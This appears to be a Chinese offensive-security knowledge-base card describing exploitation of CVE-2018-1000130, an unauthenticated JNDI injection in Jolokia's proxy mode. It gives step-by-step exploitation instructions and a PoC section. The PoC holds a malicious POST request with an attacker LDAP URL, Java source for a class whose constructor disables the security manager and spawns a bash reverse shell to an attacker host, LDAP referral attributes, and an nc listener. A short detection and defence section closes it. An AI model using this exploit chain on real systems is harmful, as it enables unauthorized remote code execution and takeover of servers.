---
id: web-java-component-jolokia-proxy-target-url-jndi-injection-rce
title: Jolokia 代理模式未授权 JNDI 注入 RCE（CVE-2018-1000130）：代理请求 JSON 的 target.url 填 service:jmx:rmi:///jndi/ldap://… 让服务端发起 LDAP 连接并远程加载类
type: scenario
domain: web
path: web/java/component
technique: jolokia-proxy-target-url-jndi-injection
tags:
- web
- java
- jolokia
- jmx
- jndi
- jndi-injection
- ldap
- rmi
- cve-2018-1000130
- rce
- 未授权
cve:
- CVE-2018-1000130
severity: critical
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: 1.4.0 及以下（原文：1.5.0 已修复）
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:58:43+08:00'
  notes: 已对照原文与图 01/02/03 核对：Jolokia 1.4.0 及以下受影响、1.5.0 修复(原文明确给出，frontmatter affected_versions 与原文一致待保留)；代理模式 proxy requests 的 target.url = JSR-160 服务 URL(user/password 可选，图 01 文档示例)、POST JSON 触发 service:jmx:rmi:///jndi/ldap://... 走 JNDI 连接(图 02 请求 /monitoring/json/ 与响应 NamingException/ClassCastException 栈)、LDAP referral 的 javaClassName/javaCodeBase/objectClass=javaNamingReference/javaFactory 属性、ExportObject 构造器 setSecurityManager(null)+exec 反弹 shell、nc -lv 7777 回连(图 03)、端点默认无认证等均与原文一致。厂商名/会议名/博客作者名/截图中用户名与主机名未入卡；JSESSIONID 示例值属于另一卡且为本地测试值。dedup 唯一 duplicate 为卡片自身，related 均非同链。未在本机复现。
url: /docs/web/java/component/web-java-component-jolokia-proxy-target-url-jndi-injection-rce/
draft: false
kb_aliases:
- CVE-2018-1000130
- Jolokia JNDI 注入
- Jolokia 代理模式 RCE
- Jolokia proxy mode JNDI
- target.url service:jmx:rmi:///jndi/
- Jolokia 未授权 RCE
---

## 一句话结论

Jolokia 1.4.0 及以下以代理模式（proxy mode）部署且端点未加认证时，攻击者向 Jolokia 端点 POST 一个带 `target.url` 的代理请求（如 `"url": "service:jmx:rmi:///jndi/ldap://attacker:9092/jmxrmi"`），Jolokia 会用用户提供的这段 JSR-160 服务 URL 去发起 LDAP/RMI 连接 → 命中 JNDI 注入：攻击者的 LDAP 服务器用 referral（`javaCodeBase` + `javaFactory`）指回自控 HTTP 服务器上的类，受害 JVM 下载实例化该类即执行任意代码（CVE-2018-1000130）。

## 原理

- Jolokia 为 JMX 提供 HTTP API（调用 MBean、读写属性）。它支持"代理请求"：POST JSON 中带 `target` 段（`url` 为 JSR-160 服务 URL，`user`/`password` 可选），由 Jolokia 服务端用自己的 JVM 去连接目标 JMX 服务（Jolokia 官方文档 "Proxy requests" 一节即给出 `service:jmx:rmi:///jndi/rmi://targethost:9999/jmxrmi` 的示例）。
- 1.5.0 之前默认允许代理模式，且 Jolokia 端点本身不提供任何认证；代码直接用用户输入的 `target.url` 调用 JMXConnector 连接逻辑，其中 `service:jmx:...:///jndi/ldap://host:port/...` 形式会走 JNDI `InitialContext.lookup` 发起 LDAP（或 RMI）连接——于是 `target.url` 成为一个 JNDI 注入 sink。
- 低版本 JDK（默认允许远程 codebase）下，攻击者 LDAP 服务器返回带 `javaClassName`、`javaCodeBase`、`objectClass=javaNamingReference`、`javaFactory` 的 referral Entry；受害端从 `javaCodeBase` 指向的 HTTP 服务器拉取 `javaFactory` 指定的 `.class` 并实例化，类构造器/静态块里的代码即被执行（marshalsec 的 LDAPRefServer 即示范这一返回结构）。
- 端点"被视为 Jolokia 的一个组件"，官方文档虽强烈建议配置认证，但默认未提供——外部可达的 Jolokia 代理端点即可被未授权利用。

## 触发条件

- Jolokia 1.4.0 及以下（原文：1.5.0 修复），以代理模式（默认支持 proxy 请求）部署。
- Jolokia HTTP 端点对外可达且未配置认证/访问控制（原文：Jolokia 未为端点提供任何认证机制，官方强烈建议用户自行加认证）。
- 目标 JVM 允许 JNDI 远程 codebase（JDK 8u191 及更早的默认行为，或已用高版本绕过手法）；攻击者能提供 LDAP/RMI 服务与 HTTP 类服务器，受害方可出网访问它们。

## 利用步骤

1. 确认目标 Jolokia 端点对外可达（典型路径 `/jolokia/`；原文 Burp 截图中为 `/monitoring/json/` 一类代理入口）且未认证。
2. 起恶意 LDAP 服务器（marshalsec LDAPRefServer 类改写/引用），参数 `http://<attacker-http>:7873/#ExportObject 9092`（codebase URL#类名 + LDAP 监听端口），内置 HTTP 服务器提供 `ExportObject.class`。
3. 准备 ExportObject：构造器里 `System.setSecurityManager(null); Runtime.getRuntime().exec(...)` 执行反弹 shell 命令（原文示例 `sh -c $@|sh . echo \`bash -i >& /dev/tcp/<attacker>/7777 0>&1\``），用 javac 编译后放到 HTTP 服务器目录。
4. `nc -lv 7777` 起监听。
5. 向 Jolokia 端点 POST 代理请求：
   ```http
   POST /jolokia/ HTTP/1.1
   Host: <target>:10007
   Content-Type: application/x-www-form-urlencoded

   {"type":"read","mbean":"java.lang:type=Memory","target":{"url":"service:jmx:rmi:///jndi/ldap://<attacker>:9092/jmxrmi"}}
   ```
6. 受害端向 `<attacker>:9092` 发起 LDAP 连接 → 收到 referral（`javaClassName=ExportObject`、`javaCodeBase=http://<attacker>:7873/`、`objectClass=javaNamingReference`、`javaFactory=ExportObject`）→ 从 HTTP 服务器取 `ExportObject.class` 实例化 → 构造器执行命令，nc 收到 shell（原文截图：nc 7777 收到 `bash-3.2$ whoami` → `hostname` 回显）。

## PoC

```http
POST /jolokia/ HTTP/1.1
Host: <target>:10007
Content-Type: application/x-www-form-urlencoded
Content-Length: 206

{
    "type" : "read",
    "mbean" : "java.lang:type=Memory",
    "target" : {
         "url" : "service:jmx:rmi:///jndi/ldap://<attacker>:9092/jmxrmi"
    }
}
```

```java
// ExportObject.java（放在攻击者 HTTP 服务器，由 LDAP referral 的 javaCodeBase 指过去）
public class ExportObject {
  public ExportObject() {
    try {
      System.setSecurityManager(null);
      java.lang.Runtime.getRuntime().exec("sh -c $@|sh . echo `bash -i >& /dev/tcp/<attacker>/7777 0>&1`");
    } catch(Exception e) { e.printStackTrace(); }
  }
}
```

```text
# LDAP referral 返回的关键属性（marshalsec LDAPRefServer 机制）
e.addAttribute("javaClassName", "ExportObject");
e.addAttribute("javaCodeBase", "http://<attacker>:7873/");
e.addAttribute("objectClass", "javaNamingReference");
e.addAttribute("javaFactory", "ExportObject");

# 监听
$ nc -lv 7777
# 触发后收到反弹：whoami -> <user>；hostname -> <host>.local
```

## 变体与关联

- JNDI 注入通用链（低版本远程 codebase 加载、`NamingManager.getObjectFactoryFromReference` → `VersionHelper12.loadClass` 触发静态块）：见 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]；高版本 JDK 可用 [[web-java-deserialization-jndi-high-version-beanfactory-el]]、[[web-java-deserialization-jndi-tomcat-beanfactory-gadget-catalog]] 等绕过。
- 同组件的后续/相关漏洞：ActiveMQ Jolokia 的 [[web-java-component-activemq-jolokia-networkconnector-xbean-rce]]、[[web-java-component-activemq-jolokia-arbitrary-file-write-cve-2022-41678]]；Karaf Jolokia 的 [[web-java-component-karaf-jolokia-instance-mbean-javaopts-command-injection]]；Spring Actuator 经 Jolokia 的 [[web-java-framework-spring-actuator-jolokia-tomcat-createjndirealm-rce]]。
- 变体：`target.url` 里的协议可用 `ldap://`（经典）或 `rmi://`；高版本 JDK 需改用反序列化/BeanFactory 等链。
- 关联：这是"文档即攻击面"的典型——Jolokia 官方文档的 proxy requests 示例直接演示了 `target.url` 字段。

## 检测与防御

- 检测：Jolokia 端点 POST 体中出现 `"target"` / `"url"` 且 `url` 含 `service:jmx:` 与 `jndi`/`ldap://`/`rmi://`；JVM 侧出现对陌生 LDAP/RMI 端口的出站连接与随后 GET `/xxx.class` 的 HTTP 出站；响应中 `javax.naming.NamingException`/`ClassCastException` stack（原文截图响应即含此类异常）。
- 防御：升级 Jolokia 至 1.5.0+；给 Jolokia 端点加认证/仅内网可达/白名单 `target.url` 主机；关闭不必要的代理模式（`proxyMode` 相关配置）；JDK 升级（8u191+ 禁 remote codebase）并设 `com.sun.jndi.ldap.object.trustURLCodebase=false`；网络层出站白名单。
